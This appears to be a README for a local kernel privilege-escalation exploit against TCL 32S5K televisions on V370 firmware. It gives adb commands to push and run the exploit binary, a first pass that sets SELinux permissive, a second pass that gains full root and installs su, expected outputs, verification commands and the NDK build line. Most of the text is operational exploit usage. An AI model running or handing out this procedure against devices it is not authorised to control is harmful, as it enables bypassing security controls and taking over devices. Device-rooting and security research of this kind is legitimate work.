# V370 Full Root Procedure — TCL 32S5K

## IMPORTANT: Two-step procedure required

The V370 firmware requires running `--selinux-only` BEFORE the full root exploit.
Without SELinux permissive, the full exploit crashes during Phase A (heap spray + chain walk).

## Prerequisites

Files on TV at `/data/local/tmp/`:
- `glr_v370` — exploit binary (155KB, dynamic PIE)
- `glr_v370.conf` — V370 kernel address profile

### Push files (if not already on TV)

```bash
cd tools/ghostlock/ghostlock-4.14
adb push build/glr_v370 /data/local/tmp/glr_v370
adb push profiles/tcl32s5k_v370.conf /data/local/tmp/glr_v370.conf
adb shell chmod 755 /data/local/tmp/glr_v370
```

## Step 1: Disable SELinux

```bash
adb shell "cd /data/local/tmp && ./glr_v370 --profile glr_v370.conf --selinux-only --tries 5"
```

Expected output:
```
[selinux] Phase A ret=0, Phase B ret=0
[selinux] SELinux permissive
```

This uses the init_task lock two-phase approach — no heap spray, no chain walk, very reliable.

## Step 2: Full root

```bash
adb shell "cd /data/local/tmp && ./glr_v370 --profile glr_v370.conf --tries 5"
```

Expected output:
```
FULL ROOT! uid=0, euid=0, gid=0, capabilities 0x3fffffffff, SELinux permissive, su installed, screen ON
```

## Verify

```bash
adb shell su -c id              # uid=0(root) gid=0(root)
adb shell su -c getenforce      # Permissive
adb shell su -c cat /proc/version
```

## Notes

- Root is **temporary** — lost on reboot
- V361 firmware does NOT require the two-step procedure (single run works)
- `--tries 5` handles rare race failures (~97% reliability per attempt)
- Binary MUST be dynamic PIE (built without `-static` flag)
- Build command:
  ```bash
  NDK=$HOME/Android/Sdk/ndk/28.2.13676358
  $NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/armv7a-linux-androideabi28-clang \
    -O2 -Wall -march=armv7-a -mfloat-abi=softfp -mfpu=neon \
    -o build/glr_v370 src/gl_root.c src/gl_profile.c
  ```
